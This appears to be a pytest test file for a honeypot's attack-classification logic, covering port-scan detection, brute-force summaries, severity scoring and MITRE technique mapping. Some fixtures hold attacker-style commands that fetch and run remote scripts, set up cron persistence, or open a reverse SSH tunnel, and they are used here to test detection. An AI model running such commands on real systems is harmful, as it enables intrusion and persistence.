import pytest

from app.attacks.domain import (
    AttackType, attack_type_for, detect_port_scan, furthest_type, mitre_for_command,
    new_summary, parse_period, severity_for, update_summary,
)


def run(attack_type, events, start=100.0):
    summary = new_summary(attack_type)
    for i, event in enumerate(events):
        summary = update_summary(attack_type, summary, event, start + i)
    return summary


def test_event_types_map_to_attack_types():
    assert attack_type_for("connection") is AttackType.RECON
    assert attack_type_for("login_failed") is AttackType.BRUTE_FORCE
    assert attack_type_for("login_success") is AttackType.INTRUSION
    assert attack_type_for("command") is AttackType.INTRUSION
    assert attack_type_for("file_download") is AttackType.MALWARE
    assert attack_type_for("tunnel") is AttackType.PERSISTENCE
    assert attack_type_for("admin_probe") is AttackType.ADMIN
    with pytest.raises(ValueError):
        attack_type_for("otra_cosa")


def test_scan_needs_distinct_ports_in_window():
    few = run(AttackType.RECON, [{"type": "connection", "dst_port": 22}] * 30)
    assert not few["is_scan"] and severity_for(AttackType.RECON, few) == 1
    many = run(AttackType.RECON, [{"type": "connection", "dst_port": p} for p in (21, 22, 23, 80, 443)])
    assert many["is_scan"] and severity_for(AttackType.RECON, many) == 2


def test_scan_not_detected_when_too_slow():
    summary = new_summary(AttackType.RECON)
    for i, port in enumerate((21, 22, 23, 80, 443)):
        summary = update_summary(AttackType.RECON, summary,
                                 {"type": "connection", "dst_port": port}, 100.0 + i * 120)
    assert not summary["is_scan"]


def test_scan_flag_is_sticky():
    summary = run(AttackType.RECON, [{"type": "connection", "dst_port": p} for p in (1, 2, 3, 4, 5)])
    summary = update_summary(AttackType.RECON, summary, {"type": "connection", "dst_port": 5}, 9999.0)
    assert summary["is_scan"]


def test_brute_force_counts_and_is_bounded():
    events = [{"type": "login_failed", "username": f"u{i}", "password": "x"} for i in range(500)]
    summary = run(AttackType.BRUTE_FORCE, events)
    assert summary["attempts"] == 500
    assert len(summary["usernames"]) <= 50          # un atacante no puede inflar el resumen
    assert summary["passwords"] == {"x": 500}


def test_intrusion_login_commands_and_download_severity():
    plain = run(AttackType.INTRUSION, [
        {"type": "login_success", "username": "root", "password": "123456"},
        {"type": "command", "command": "ls -la"}])
    assert plain["login_count"] == 1 and plain["command_count"] == 1
    assert severity_for(AttackType.INTRUSION, plain) == 4
    dangerous = run(AttackType.INTRUSION, [
        {"type": "command", "command": "wget http://x/y.sh; chmod +x y.sh"}])
    assert severity_for(AttackType.INTRUSION, dangerous) == 5


def test_text_from_attacker_is_clipped():
    summary = run(AttackType.INTRUSION, [{"type": "command", "command": "A" * 5000}])
    assert len(summary["commands"][0]) == 300


def test_malware_persistence_and_admin():
    malware = run(AttackType.MALWARE, [{"type": "file_download", "url": "http://x/a", "sha256": "a" * 64}])
    assert malware["file_count"] == 1 and severity_for(AttackType.MALWARE, malware) == 5
    persist = run(AttackType.PERSISTENCE, [{"type": "tunnel", "detail": "ssh -R 9000:..."}])
    assert persist["items"] == ["ssh -R 9000:..."] and severity_for(AttackType.PERSISTENCE, persist) == 5
    admin = run(AttackType.ADMIN, [{"type": "admin_probe", "dst_port": 49222, "username": "root"}] * 5)
    assert severity_for(AttackType.ADMIN, run(AttackType.ADMIN, [{"type": "admin_probe"}])) == 3
    assert severity_for(AttackType.ADMIN, admin) == 4


def test_update_summary_does_not_mutate_input():
    original = new_summary(AttackType.BRUTE_FORCE)
    update_summary(AttackType.BRUTE_FORCE, original, {"type": "login_failed", "username": "a"}, 1.0)
    assert original["attempts"] == 0


def test_furthest_type():
    assert furthest_type(["recon", "brute_force"]) is AttackType.BRUTE_FORCE
    assert furthest_type(["intrusion", "malware", "recon"]) is AttackType.MALWARE
    assert furthest_type([]) is None


def test_detect_port_scan_function():
    assert detect_port_scan([(100.0 + i, 1000 + i) for i in range(12)], threshold=10, window=60)
    assert not detect_port_scan([(100.0 + i, 22) for i in range(50)], threshold=10, window=60)


def test_mitre_mapping():
    techniques = mitre_for_command("cd /tmp; wget http://x/a.sh; chmod +x a.sh; crontab -l")
    assert any(t.startswith("T1105") for t in techniques)
    assert any(t.startswith("T1053.003") for t in techniques)
    assert mitre_for_command("echo hola") == []


def test_parse_period():
    assert parse_period("24h") == 86400
    assert parse_period("7d") == 7 * 86400
    assert parse_period("hoy") == 86400
    assert parse_period("todo") is None
    assert parse_period(None) == 86400
    for bad in ("0h", "abc", "5x", "-3d"):
        with pytest.raises(ValueError):
            parse_period(bad)
